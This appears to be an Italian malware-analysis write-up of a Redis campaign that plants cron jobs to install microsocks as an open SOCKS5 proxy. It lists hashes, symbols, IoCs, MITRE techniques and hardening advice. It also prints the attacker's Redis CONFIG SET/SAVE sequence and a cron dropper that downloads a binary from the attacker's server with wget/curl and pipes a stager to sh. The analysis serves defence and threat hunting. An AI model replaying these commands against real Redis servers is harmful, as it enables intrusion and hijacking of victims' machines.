# 14 — Redis `a4hunt` / `.a4m2` (`microsocks` Proxyjacking)

> **Nota difensiva:** Solo analisi statica e telemetria passiva. Il binario ELF originale è conservato in quarantena (`chmod 0444`) nell'archivio locale e non è distribuito nel repository pubblico.

---

## 1. Identificativi del campione

| Campo | Valore |
|---|---|
| **Nome file catturato** | `f3a9f3c62cf1fb37_redis_microsocks.elf` |
| **Dimensione** | `1,200,264` byte (`1.14 MiB`) |
| **Formato** | `ELF 64-bit LSB executable, x86-64, version 1 (GNU/Linux), statically linked, not stripped` |
| **SHA-256** | `f3a9f3c62cf1fb3756996f6aa02aec4a83b31e84a11ff28987db912d527fc7a0` |
| **SHA-1** | `04b2a5d184706947d6620374f57d4295bf8518a3` |
| **MD5** | `e83ea54141b53178c4bc4a4150a1e0e5` |
| **GNU BuildID (SHA-1)** | `d9aae1fd3b4c42378a3140906564a437b03fc534` |
| **Compilatore (`.comment`)** | `GCC: (Ubuntu 11.4.0-1ubuntu1~22.04.3) 11.4.0` |
| **Sorgente compilato (`STT_FILE`)** | `sockssrv.c` (`rofl0r/microsocks` v1.0.5+) |
| **Stager Ondata 3** | `6e31b0b992be26ea_redis_d` (`523 B`, `#!/bin/sh`, SHA-256 `6e31b0b992be26ea1312473ebe5d1164e400f4dc077c258f084f21a7685f7ec8`) |
| **Stager Ondata 4** | `64a1e3e32d2370e8_redis_d` (`1,006 B`, `#!/bin/sh`, SHA-256 `64a1e3e32d2370e8bbe428dd13cd5b114bc183a3456c67b5ce87b3b9515e5c0e`) |
| **VirusTotal** | https://www.virustotal.com/gui/file/f3a9f3c62cf1fb3756996f6aa02aec4a83b31e84a11ff28987db912d527fc7a0 |

### Sezioni ELF principali (`32` sezioni totali)

| Sezione | Indirizzo VMA | Offset | Dimensione | Note |
|---|---:|---:|---:|---|
| `.text` | `0x00401200` | `0x001200` | `0x0cca68` (`838,248 B`) | `~6 KB` codice applicativo (`0x401880`–`0x402fa0`), resto `glibc` statica |
| `.rodata` | `0x004d0000` | `0x0d0000` | `0x01f514` (`128,276 B`) | Stringhe `microsocks` in `0x4d0007`–`0x4d0594` |
| `.eh_frame` | `0x004ef518` | `0x0ef518` | `0x011388` (`70,536 B`) | Metadati unwind |

---

## 2. Telemetria e Timeline dell'Attacco (`2026-12-07`, Redis `6379/tcp`)

- **IP Sorgente / Payload Server**: `54.86.87[.]30` (`ec2-54-86-87-30.compute-1.amazonaws.com`, AWS `us-east-1`)
- **URL di staging**: `hxxp://54.86.87[.]30:8899/microsocks` (binario ELF) e `hxxp://54.86.87[.]30:8899/d?p=23448` (stager shell Ondata 3)

| Timestamp (UTC) | Fase | Comando Redis osservato |
|---|---|---|
| `16:06:35.976Z` | Recon | `INFO server` → `CONFIG GET dir` → `CONFIG GET dbfilename` |
| `16:06:42.238Z` | Ondata 1 (`/etc/cron.d`) | `CONFIG SET dir /etc/cron.d` → `CONFIG SET dbfilename a4hunt` → `SET a4x <cron_v1>` → `SAVE` |
| `16:06:48.525Z` | Ondata 1 (`/var/spool/cron`) | `CONFIG SET dir /var/spool/cron` → `CONFIG SET dbfilename root` → `SET a4x <cron_v1>` → `SAVE` |
| `16:06:55.713Z` | Ondata 1 (`crontabs`) | `CONFIG SET dir /var/spool/cron/crontabs` → `CONFIG SET dbfilename root` → `SAVE` |
| `16:28:21.997Z` | Ondata 2 (lockfile) | `CONFIG SET dir /etc/cron.d` → `SET a4x <cron_v2>` → `SAVE` |
| `16:28:28.045Z` | Ondata 2 (`/var/spool/cron`) | `CONFIG SET dir /var/spool/cron` → `SET a4x <cron_v2>` → `SAVE` |
| `17:02:43.629Z` | Ondata 3 (`/d?p=23448`) | `CONFIG SET dir /etc/cron.d` → `SET a4x <cron_v3 pipe-to-shell>` → `SAVE` |
| `17:02:49.928Z` | Ondata 3 (`/var/spool/cron`) | `CONFIG SET dir /var/spool/cron` → `SET a4x <cron_v3 pipe-to-shell>` → `SAVE` |
| `17:02:56.221Z` | Ondata 3 (`crontabs`) | `CONFIG SET dir /var/spool/cron/crontabs` → `SET a4x <cron_v3 pipe-to-shell>` → `SAVE` |
| `18:51:20.594Z` | Ondata 4 (`/d?p=23448` v2) | `CONFIG SET dir /etc/cron.d` → `SET a4x <cron_v3 pipe-to-shell>` → `SAVE` (serve stager `1,006 B`) |
| `19:24:52.610Z` | Ondata 4 (replay) | Stessa sequenza su `/etc/cron.d`, `/var/spool/cron`, `/var/spool/cron/crontabs` |

### Evoluzione tra Ondate 1 (`16:06Z`), 2 (`16:28Z`), 3 (`17:02Z`) e 4 (`18:51Z`)

- **Ondata 1 (`pgrep` guard)**:
  ```sh
  SHELL=/bin/sh
  PATH=/usr/bin:/bin
  * * * * * root if ! pgrep -f 'a4m2 -p 23448' >/dev/null 2>&1; then \
    pkill -f 'a4m -p 23448' >/dev/null 2>&1; \
    F=/var/tmp/.a4m2; \
    (wget -qO $F hxxp://54.86.87[.]30:8899/microsocks || curl -fsS -o $F hxxp://54.86.87[.]30:8899/microsocks) >/dev/null 2>&1; \
    chmod +x $F 2>/dev/null; \
    for P in /var/tmp /root /opt /usr/local/bin /dev/shm /tmp; do \
      cp $F $P/.a4m2 2>/dev/null; chmod +x $P/.a4m2 2>/dev/null; \
      ( if command -v setsid >/dev/null 2>&1; then setsid $P/.a4m2 -p 23448 >/dev/null 2>&1 & \
        else nohup $P/.a4m2 -p 23448 >/dev/null 2>&1 & fi ); \
    done; fi
  ```
- **Ondata 2 (file sentinella `M=/var/tmp/.a4m2.23448`)**: sostituisce `if ! pgrep -f 'a4m2 -p 23448'` con `M=/var/tmp/.a4m2.23448; if [ ! -f $M ]; then pkill -f '[.]a4m -p 23448' ...` + healthcheck `elif ! bash -c 'exec 3<>/dev/tcp/127.0.0.1/23448'`.
- **Ondata 3 (stager dinamico `/d?p=23448`, `17:02Z`)**: riduce la riga cron a un one-liner `(curl -fsS 'hxxp://54.86.87[.]30:8899/d?p=23448' 2>/dev/null || wget -qO- ...) | sh ; sleep 1 ; echo A4OK`. La route `/d?p=23448` genera uno script `#!/bin/sh` ([`modules/04_wave3_stager.sh`](modules/04_wave3_stager.sh), `523 B`) che unifica il controllo sentinel e healthcheck (`if [ ! -f $M ] || ! bash -c 'exec 3<>/dev/tcp/127.0.0.1/23448'`) e avvia `.a4m2` con `setsid`.
- **Ondata 4 (stager dinamico `/d?p=23448` v2, `18:51Z` / `19:24Z`)**: aggiorna lo script server-side su `/d?p=23448` ([`modules/05_wave4_stager.sh`](modules/05_wave4_stager.sh), `1,006 B`): aggiunge `export no_proxy='*' NO_PROXY='*'` e `curl --noproxy '*'`, sostituisce il lockfile/bashism con un PIDfile POSIX (`M=/tmp/.a4m2.23448.pid` + `kill -0 $(cat $M)`), verifica che il binario scaricato sia `>= 30000` byte con fallback su `/var/tmp/.a4m2`, e nel ciclo sulle 5 directory attende `sleep 0.4` salvando `$PID > $M` solo se `kill -0 $PID` ha successo (escludendo le copie terminate per `EADDRINUSE`).
- **Analisi operativa del dropper**:
  - **Bug `pgrep -f` nell'Ondata 1 (riprodotto in laboratorio)**: `cron` esegue il job tramite `sh -c "<riga>"`, che contiene già la stringa `a4m2 -p 23448`. Riprodotto con `sh -c "pgrep -f 'prova -p 1' && echo TROVATO; sleep 0 # prova -p 1"`: `pgrep -f` matcha la shell stessa (`TROVATO`), rendendo `! pgrep` sempre falso e bloccando il download. Questo spiega il passaggio (22 minuti dopo) al file sentinella `/var/tmp/.a4m2.23448` e l'uso delle parentesi quadre `[.]a4m` per evitare il self-match.
  - **Iterazione precedente (`.a4m`)**: `pkill -f 'a4m -p 23448'` / `'[.]a4m -p 23448'` mira a sostituire una versione anteriore della stessa campagna (utile come pivot di threat hunting).
  - **Efficacia dei percorsi cron (spray-and-pray)**: `/var/spool/cron/root` (RHEL) e `/var/spool/cron/crontabs/root` (Debian/Ubuntu) sono crontab utente e rifiutano il campo username `root` nella riga `* * * * * root ...`; inoltre Debian/Ubuntu richiede permessi `0600` su `crontabs/` mentre Redis `SAVE` crea file `0644`. L'unico vettore realmente efficace è **`/etc/cron.d/a4hunt`** (nome senza punti, altrimenti ignorato da `cron.d`), e solo se Redis gira come `root`.
  - **Origine del campione in archivio**: il server di staging serviva il binario già alle `16:06Z` (download diretto automatizzato del collector alle `16:06:42.998Z`, `0,76 s` dopo `CONFIG SET dir /etc/cron.d` / `SET a4x`, comportamento proprio del sensore e non dell'attaccante). Il cron dell'Ondata 1, per il self-match di `pgrep -f`, non avrebbe mai raggiunto il ramo di download su una vittima reale. L'Ondata 2 (`16:28Z`) è la prima il cui cron avrebbe scaricato ed eseguito il binario.
  - **Fingerprint HTTP dello staging**: `HEAD /microsocks` restituisce `501 Unsupported method ('HEAD')`, mentre `GET /microsocks` restituisce `200 OK` (`Server: a4 Python/3.10.12`, `Content-Type: application/octet-stream`, `Content-Length: 1200264`, senza header `Last-Modified`), coerente con un `BaseHTTPRequestHandler` custom che implementa solo `do_GET`.
  - **Ciclo sulle 6 directory (verificato su `SO_REUSEADDR`)**: copia ed esegue `.a4m2` in `/var/tmp`, `/root`, `/opt`, `/usr/local/bin`, `/dev/shm`, `/tmp`. In `server_setup` (`0x402160`) il binario imposta solo `SO_REUSEADDR` (non `SO_REUSEPORT`): verificato con socket test benigno che la seconda `bind()` sulla stessa porta in `LISTEN` fallisce con `errno 98` (`Address already in use` / `EADDRINUSE`), quindi solo la prima istanza resta attiva (`perror("server_setup")` + `return 1` silenziati da `>/dev/null 2>&1`) e le altre 5 forniscono solo ridondanza su disco.
- **Impatto**: `microsocks` viene avviato **senza `-u` né `-P`**, esponendo un **proxy SOCKS5 non autenticato su `0.0.0.0:23448`** (proxyjacking / anonimizzazione traffico).

---

## 3. Analisi Statica e Mappa Simboli (`nm -n -S` + `objdump`)

Il binario non è strippato: tutte le 22 funzioni/simboli applicativi occupano solo `~6 KB` e corrispondono esattamente a `rofl0r/microsocks` upstream (nessuna backdoor, nessun beacon C2, nessuna credenziale hardcoded).

| Indirizzo | Size | Simbolo | Modulo ricostruito |
|---|---:|---|---|
| `0x401200` | `0x009` | `handshake.cold` | [02_socks5_handshake_and_relay.c](modules/02_socks5_handshake_and_relay.c) |
| `0x401880` | `0x59a` | `main` | [01_main_and_cli.c](modules/01_main_and_cli.c) |
| `0x401f50` | `0x09b` | `resolve` | [03_server_and_sblist.c](modules/03_server_and_sblist.c) |
| `0x401ff0` | `0x0d6` | `resolve_sa` | [03_server_and_sblist.c](modules/03_server_and_sblist.c) |
| `0x4020d0` | `0x02a` | `bindtoip` | [03_server_and_sblist.c](modules/03_server_and_sblist.c) |
| `0x402100` | `0x059` | `server_waitclient` | [03_server_and_sblist.c](modules/03_server_and_sblist.c) |
| `0x402160` | `0x18f` | `server_setup` | [03_server_and_sblist.c](modules/03_server_and_sblist.c) |
| `0x4022f0` | `0x097` | `is_in_authed_list` | [02_socks5_handshake_and_relay.c](modules/02_socks5_handshake_and_relay.c) |
| `0x402390` | `0x152` | `copyloop` | [02_socks5_handshake_and_relay.c](modules/02_socks5_handshake_and_relay.c) |
| `0x4024f0` | `0x022` | `zero_arg` | [01_main_and_cli.c](modules/01_main_and_cli.c) |
| `0x402520` | `0x75c` | `handshake` | [02_socks5_handshake_and_relay.c](modules/02_socks5_handshake_and_relay.c) |
| `0x402c80` | `0x042` | `clientthread` | [02_socks5_handshake_and_relay.c](modules/02_socks5_handshake_and_relay.c) |
| `0x402cd0`–`0x402f40` | `0x2d0` | `sblist_*` (`10` fn) | [03_server_and_sblist.c](modules/03_server_and_sblist.c) |

### Stringhe chiave in `.rodata` (`0x4d0007`–`0x4d0558`)

| Offset VMA | Stringa |
|---|---|
| `0x4d001b` | `0.0.0.0` |
| `0x4d0040` | `:1qb:t:i:p:u:P:w:` |
| `0x4d00a0` | `client[%d] %s: connected to %s:%d` |
| `0x4d00f0` | `MicroSocks SOCKS5 Server` |
| `0x4d0122` | `usage: microsocks -1 -q -t timeout -i listenip -p port -u user -P pass -b bindaddr -w ips` |
| `0x4d0500` | `error: user and pass must be used together` |
| `0x4d0558` | `error: -1/-w options must be used together with user/pass` |

---

## 4. IoC, MITRE ATT&CK e Mitigazione

### Indicatori di Compromissione (IoC)

| Tipo | Indicatore | Ruolo |
|---|---|---|
| IPv4 | `54.86.87[.]30` | Staging HTTP (`8899/tcp`) e scanner Redis (`6379/tcp`) |
| PTR | `ec2-54-86-87-30.compute-1.amazonaws.com` | Infrastruttura AWS EC2 (`us-east-1`) |
| URL / Porta | `hxxp://54.86.87[.]30:8899/microsocks`, `hxxp://54.86.87[.]30:8899/d?p=23448` (`8899/tcp`) | Distribuzione binario `microsocks` e stager dinamico Ondata 3 |
| HTTP Banner | `Server: a4 Python/3.10.12` (body `/` = `a4`) | Server staging custom su `:8899` |
| SHA-256 (ELF) | `f3a9f3c62cf1fb3756996f6aa02aec4a83b31e84a11ff28987db912d527fc7a0` | Binario ELF x86-64 statico (`microsocks`) |
| SHA-256 (Script v3) | `6e31b0b992be26ea1312473ebe5d1164e400f4dc077c258f084f21a7685f7ec8` | Stager shell Ondata 3 (`/d?p=23448`, `523 B`) |
| SHA-256 (Script v4) | `64a1e3e32d2370e8bbe428dd13cd5b114bc183a3456c67b5ce87b3b9515e5c0e` | Stager shell Ondata 4 (`/d?p=23448`, `1,006 B`) |
| Redis Key | `a4x` | Chiave usata per scrivere i payload cron via `SET a4x` |
| Artefatti host | `/etc/cron.d/a4hunt`, `/var/tmp/.a4m2`, `/var/tmp/.a4m2.23448`, `/tmp/.a4m2.23448.pid`, `.a4m` (v1), `23448/tcp` | Persistenza cron, sentinel/PIDfile e proxy SOCKS5 |

### MITRE ATT&CK
- **`T1190`** (Exploit Public-Facing Application) — Redis esposto senza autenticazione.
- **`T1053.003`** (Scheduled Task/Job: Cron) — `CONFIG SET dir /etc/cron.d` + `SAVE` su `a4hunt`.
- **`T1105`** (Ingress Tool Transfer) — Download del binario da `:8899/microsocks` via `wget`/`curl`.
- **`T1059.004`** (Command and Scripting Interpreter: Unix Shell) — Esecuzione dropper e healthcheck `/dev/tcp` via `/bin/sh` e `bash`.
- **`T1564.001`** (Hide Artifacts: Hidden Files and Directories) — Dotfile `.a4m2`, `.a4m2.23448` e `.a4m` (v1) in 6 directory di sistema.
- **`T1496`** (Resource Hijacking) — Proxyjacking tramite `microsocks` aperto su `0.0.0.0:23448`.

### Hardening & Detection
- Non eseguire Redis come `root`, mantenere `protected-mode yes`, vincolare a `127.0.0.1`, impostare `requirepass` / ACL e disabilitare `CONFIG` (`rename-command CONFIG ""`).
- **YARA**: [`../yara/redis_a4hunt_microsocks.yar`](../../../../yara/redis_a4hunt_microsocks.yar).
- **Network Detection**: monitorare `CONFIG SET dir /etc/cron.d` su `6379/tcp`, connessioni in uscita da host Redis verso `8899/tcp` e handshake SOCKS5 in ingresso (`05 01 00`) su `23448/tcp`.

## Decompilazione

Ghidra 11.4.3 (headless, script `script/DecompileFiltered.java`), poi `clean_c.py`: tolti i commenti WARNING di Ghidra e, dove indicato, le funzioni di libreria.

| File in `decompiled/` | Dimensione | Cosa contiene |
|---|---:|---|
| `microsocks_x64.c` | 483 KB | esportazione completa Ghidra |
| `microsocks_x64.indice_funzioni.tsv` | 7 KB | indirizzo, righe, nome |
| `microsocks_x64.principali.c` | 27 KB | selezione funzioni principali |

Programma open source (microsocks) compilato staticamente; con simboli. Le funzioni di libc sono state scartate.
